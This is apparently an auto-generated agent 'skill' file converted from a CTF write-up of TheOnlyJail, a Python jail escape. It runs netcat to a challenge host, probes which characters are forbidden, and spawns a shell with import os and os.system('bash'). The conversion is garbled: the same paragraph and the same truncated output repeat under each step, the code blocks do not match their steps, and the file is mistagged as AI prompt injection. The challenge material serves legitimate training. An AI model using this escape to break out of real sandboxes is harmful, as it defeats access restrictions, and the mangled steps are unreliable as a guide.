---
id: challenge-theonlyjail-36ee65
name: TheOnlyJail
description: Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: misc
triggers: [theonlyjail, ai_prompt_injection, unknown]
tools: [netcat, python, docker]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-66d6cc0ca63d
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# TheOnlyJail

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-66d6cc0ca63d.json` (`TECH-78049162E3B11294`)
**Source validation:** `imported`

## When to use

- TheOnlyJail
- ai_prompt_injection
- Unknown

## Steps

### 1. Escape the jail

In this challenge, we can connect to a docker instance: In a typical CTF pyjail challenge, we need to escape the restricted environment. First off, enumerate which characters are allowed: As you can see, many characters are forbidden. However, some characters are allowed: Hmm... If '() are allowed, can we import some Python libraries? Oh!! We can! Most importantly, we can execute OS commands!! Let's try to spawn a shell! Nice! We successfully break out the pyjail! Let's use find to find the flag

```bash
┌[siunam♥earth]-(~/ctf/Incognito-4.0/massive)-[2023.02.18|14:29:16(HKT)]
└> nc -nv {target_ip} 3333
(UNKNOWN) [{target_ip}] 3333 (?) open
Welcome to the IIITL Jail! Escape if you can
jail>
```

**Expected:** jail> import os jail> os.system('id') uid=1000(ctf) gid=1000(ctf) groups=1000(ctf) ... jail> os.system('bash') whoami;hostname;id ctf 32d84834a037 uid=1000(ctf) gid=1000(ctf) groups=1000(ctf) ls -lah total 72K drwxr-xr-x 1 root root 4.0K Feb 18 05:03 . drwxr-xr-x 1 root root 4.0K Feb 18 05:03 .. -rwxr-xr-x 1 root root 0 Feb 18 05:03 .dockerenv lrwxrwxrwx 1 root root 7 Jan 26 02:03 bin -> usr/bin drwxr-xr-x 2 root root 4.0K Apr 18 2022 boot drwxr-xr-x 5 root root 340 Feb 18 05:03 dev drwxr-xr-x 1

### 2. Escape the jail (command 2)

In this challenge, we can connect to a docker instance: In a typical CTF pyjail challenge, we need to escape the restricted environment. First off, enumerate which characters are allowed: As you can see, many characters are forbidden. However, some characters are allowed: Hmm... If '() are allowed, can we import some Python libraries? Oh!! We can! Most importantly, we can execute OS commands!! Let's try to spawn a shell! Nice! We successfully break out the pyjail! Let's use find to find the flag

```bash
jail> !
Error: Error: forbidden character '!'
jail> @
Error: Error: forbidden character '@'
jail> #
Error: Error: forbidden character '#'
jail> $
Error: Error: forbidden character '$'
jail> %
Error: Error: forbidden character '%'
jail> ^
Error: Error: forbidden character '^'
jail>
```

**Expected:** jail> import os jail> os.system('id') uid=1000(ctf) gid=1000(ctf) groups=1000(ctf) ... jail> os.system('bash') whoami;hostname;id ctf 32d84834a037 uid=1000(ctf) gid=1000(ctf) groups=1000(ctf) ls -lah total 72K drwxr-xr-x 1 root root 4.0K Feb 18 05:03 . drwxr-xr-x 1 root root 4.0K Feb 18 05:03 .. -rwxr-xr-x 1 root root 0 Feb 18 05:03 .dockerenv lrwxrwxrwx 1 root root 7 Jan 26 02:03 bin -> usr/bin drwxr-xr-x 2 root root 4.0K Apr 18 2022 boot drwxr-xr-x 5 root root 340 Feb 18 05:03 dev drwxr-xr-x 1

### 3. Escape the jail (command 3)

In this challenge, we can connect to a docker instance: In a typical CTF pyjail challenge, we need to escape the restricted environment. First off, enumerate which characters are allowed: As you can see, many characters are forbidden. However, some characters are allowed: Hmm... If '() are allowed, can we import some Python libraries? Oh!! We can! Most importantly, we can execute OS commands!! Let's try to spawn a shell! Nice! We successfully break out the pyjail! Let's use find to find the flag

```bash
*()='":.,
```

**Expected:** jail> import os jail> os.system('id') uid=1000(ctf) gid=1000(ctf) groups=1000(ctf) ... jail> os.system('bash') whoami;hostname;id ctf 32d84834a037 uid=1000(ctf) gid=1000(ctf) groups=1000(ctf) ls -lah total 72K drwxr-xr-x 1 root root 4.0K Feb 18 05:03 . drwxr-xr-x 1 root root 4.0K Feb 18 05:03 .. -rwxr-xr-x 1 root root 0 Feb 18 05:03 .dockerenv lrwxrwxrwx 1 root root 7 Jan 26 02:03 bin -> usr/bin drwxr-xr-x 2 root root 4.0K Apr 18 2022 boot drwxr-xr-x 5 root root 340 Feb 18 05:03 dev drwxr-xr-x 1

## Placeholders to review

`HKT`, `UNKNOWN`, `IIITL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
